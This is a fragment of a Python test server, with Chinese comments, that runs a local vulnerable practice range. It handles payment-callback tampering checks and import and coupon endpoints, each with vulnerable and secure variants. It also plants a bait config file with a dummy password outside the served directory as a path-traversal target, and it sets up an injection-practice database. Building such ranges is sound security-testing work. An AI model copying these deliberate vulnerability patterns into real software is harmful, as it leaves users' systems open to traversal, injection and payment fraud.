                    self.json(400, {"error": "amount or currency mismatch"}); return
            except ValueError:
                self.json(400, {"error": "bad amount"}); return
            with SHOP_LOCK:
                if o["status"] != "pending":   # 状态机 + 幂等：非待支付态直接忽略
                    self.json(200, {"received": True, "ignored": True, "status": o["status"]}); return
                if status == "SUCCESS":
                    o["status"] = "paid"
                    o["shipped"] = 1
            self.json(200, {"received": True, "order_id": oid, "shipped": o.get("shipped", 0)})
        elif pr.path == "/shop/pay":
            # 模拟支付平台：用户真实付款后由平台发起回调
            # 仅用于让探针拿到一个「合法已支付」订单做基线；金额不可指定（防 0.01 替换的对照）
            form = urllib.parse.parse_qs(self.body_str())
            oid = form.get("order_id", [""])[0]
            o = SHOP_ORDERS.get(oid)
            if not o:
                self.json(404, {"error": "no such order"}); return
            sig = pay_sign(oid, str(o["amount"]), "SUCCESS")
            body = urllib.parse.urlencode({"order_id": oid, "status": "SUCCESS", "amount": str(o["amount"]),
                                           "currency": o["currency"], "merchant": "range-merchant",
                                           "sign": sig}).encode()
            req = urllib.request.Request("http://127.0.0.1:%d/shop/notify/secure" % self.server.server_address[1],
                                         data=body)
            try:
                with urllib.request.urlopen(req, timeout=5) as r:
                    r.read()
            except Exception:
                pass
            self.json(200, {"paid": True, "order_id": oid})
        elif pr.path in ("/api/import", "/api/import/secure"):
            self.import_post(pr.path)
        elif pr.path in ("/api/coupon", "/api/coupon/secure"):
            self.coupon_post(pr.path)
        else:
            self.reply(404, "nope", "text/plain")

def main():
    global UPDIR
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=18087)
    ap.add_argument("--updir", default=UPDIR)
    args = ap.parse_args()
    UPDIR = args.updir
    os.makedirs(UPDIR, exist_ok=True)
    # 路径穿越靶场的目录：根目录内放正常文件，根目录之外的同级目录放「诱饵」配置文件。
    # 全部位于系统临时目录下，由本进程独占，退出时清理。
    shutil.rmtree(FILES_ROOT, ignore_errors=True)
    shutil.rmtree(FILES_BAIT_DIR, ignore_errors=True)
    os.makedirs(os.path.join(FILES_ROOT, "docs"))
    os.makedirs(FILES_BAIT_DIR)
    with open(os.path.join(FILES_ROOT, "docs", "readme.txt"), "w", encoding="utf-8") as f:
        f.write("public readme\n")
    with open(os.path.join(FILES_ROOT, "..", os.path.basename(FILES_BAIT_DIR), "db-config.ini"), "w", encoding="utf-8") as f:
        f.write("[db]\nhost=127.0.0.1\nuser=shop_ro\npassword=RANGE-DB-PASSWORD-SECRET\n")
    # 注入深度靶场的共享库（products/orders/audit/heavy）
    if os.path.exists(DEEP_DB):
        os.remove(DEEP_DB)
    deep_db_init()
    srv = ThreadingHTTPServer(("127.0.0.1", args.port), Handler)
    print("range on http://127.0.0.1:" + str(args.port), "updir:", UPDIR)
    srv.serve_forever()

if __name__ == "__main__":
    main()